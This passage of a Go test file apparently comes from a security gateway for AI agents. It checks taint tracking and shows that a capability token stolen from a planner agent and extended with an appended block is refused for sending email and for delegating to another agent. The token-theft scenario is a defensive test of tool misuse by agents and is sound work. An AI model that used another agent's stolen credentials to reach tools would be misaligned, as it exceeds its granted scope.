	}
	// With no untrusted read anywhere, the engine's taint is named.
	var only taints
	only.read("worker", "send_email", "c", t0, ttl, true)
	if tt, ok := only.get("worker", "c", t0); !ok || !tt.byEngine {
		t.Fatalf("taint = %+v, want the engine's", tt)
	}
}

// A token taken from the agent it was minted for, with a block appended by
// whoever took it, gets the thief nothing at the gateway (I4, T05).
func TestAStolenTokenWithAnAppendedBlockIsRefused(t *testing.T) {
	te := setupTasks(t, scopeReadAndSendToDana)
	raw, err := base64.RawURLEncoding.DecodeString(te.start()) // the planner's token
	if err != nil {
		t.Fatal(err)
	}
	tok, err := biscuit.Unmarshal(raw)
	if err != nil {
		t.Fatal(err)
	}
	blk := tok.CreateBlock()
	if err := blk.AddFact(biscuit.Fact{Predicate: biscuit.Predicate{Name: "note", IDs: []biscuit.Term{biscuit.String("hi")}}}); err != nil {
		t.Fatal(err)
	}
	next, err := tok.Append(rand.Reader, blk.Build())
	if err != nil {
		t.Fatal(err)
	}
	b, err := next.Serialize()
	if err != nil {
		t.Fatal(err)
	}
	stolen := base64.RawURLEncoding.EncodeToString(b)
	if ok, body := te.tool("executor", stolen, "send_email", map[string]any{"to": "dana@acme.example"}); ok {
		t.Fatalf("a stolen token reached the tool server: %s", body)
	}
	status, _ := te.do(te.client(id(t, "agent", "executor")), "POST", "/a2a/worker/", sendMessage("x"), tasktoken.Header, stolen)
	if status != http.StatusForbidden || te.agents["worker"].count() != 0 {
		t.Fatalf("a stolen token delegated: status %d", status)
	}
}
